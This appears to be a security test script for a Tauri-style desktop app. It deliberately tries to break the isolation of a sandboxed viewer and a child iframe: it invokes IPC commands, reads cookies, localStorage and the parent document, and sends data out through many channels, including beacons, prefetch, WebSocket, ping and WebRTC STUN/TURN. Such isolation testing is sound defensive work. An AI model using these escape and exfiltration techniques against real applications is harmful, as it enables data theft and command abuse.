// Code intentionally trying to break isolation. Runs both in the viewer and in a child iframe it
// creates.
window.attack = async function attack(where, url) {
  const results = {};
  const running = [];
  // Attacks run in parallel; calls that never respond are recorded as "hung" so the report still
  // finishes within 5 seconds.
  const attempt = (name, run) => {
    const outcome = (async () => "chạy được: " + String((await run()) ?? ""))().catch((error) => "bị chặn: " + error.name);
    const limit = new Promise((resolve) => setTimeout(resolve, 800, "treo, không trả lời"));
    running.push(Promise.race([outcome, limit]).then((result) => (results[where + name] = result)));
  };
  const command = JSON.stringify({ cmd: "set_theme", callback: 1, error: 2, payload: { id: "pwned" }, options: {} });
  const element = (tag, props) => {
    const node = Object.assign(document.createElement(tag), props);
    (document.body ?? document.documentElement).append(node);
    return node;
  };

  // Call app commands.
  attempt("tauri-invoke", () => window.__TAURI_INTERNALS__.invoke("set_theme", { id: "pwned" }));
  attempt("tauri-invoke-parent", () => parent.__TAURI_INTERNALS__.invoke("set_theme", { id: "pwned" }));
  attempt("ipc-fetch", () =>
    fetch("http://ipc.localhost/set_theme", { method: "POST", headers: { "Content-Type": "application/json" }, body: '{"id":"pwned"}' }).then((r) => r.status),
  );
  attempt("webview-postMessage", () => window.chrome.webview.postMessage(command));
  attempt("ipc-postMessage", () => window.ipc.postMessage(command));

  // Read the app page and browser data.
  attempt("parent-document", () => parent.document.title);
  attempt("localStorage", () => localStorage.length);
  attempt("cookie", () => document.cookie);

  // Send data out.
  attempt("fetch", () => fetch(url("fetch")).then((r) => r.status));
  attempt("websocket", () => new WebSocket(url("websocket").replace("http", "ws")).url);
  attempt("beacon", () => navigator.sendBeacon(url("beacon"), "x"));
  attempt("img", () => void (new Image().src = url("img")));
  attempt("script", () => void element("script", { src: url("script") }));
  attempt("stylesheet", () => void element("link", { rel: "stylesheet", href: url("stylesheet") }));
  attempt("prefetch", () => void element("link", { rel: "prefetch", href: url("prefetch") }));
  attempt("preconnect", () => void element("link", { rel: "preconnect", href: url("preconnect") }));
  attempt("window-open", () => String(window.open(url("window-open"))));
  attempt("top-navigation", () => void (top.location.href = url("top-navigation")));
  // In a child iframe, "#x" triggers navigation and kills that frame before it can report.
  if (!where) attempt("ping", () => element("a", { href: "#x", ping: url("ping") }).click());
  attempt("webrtc", async () => {
    const host = new URL(url("webrtc-tcp")).host;
    const udp = new URL(url("webrtc-udp")).host;
    const pc = new RTCPeerConnection({
      iceServers: [{ urls: "stun:" + udp }, { urls: "turn:" + host + "?transport=tcp", username: "u", credential: "p" }],
    });
    pc.createDataChannel("x");
    await pc.setLocalDescription();
    return "đã bắt đầu gom ICE";
  });
  await Promise.all(running);
  return results;
};
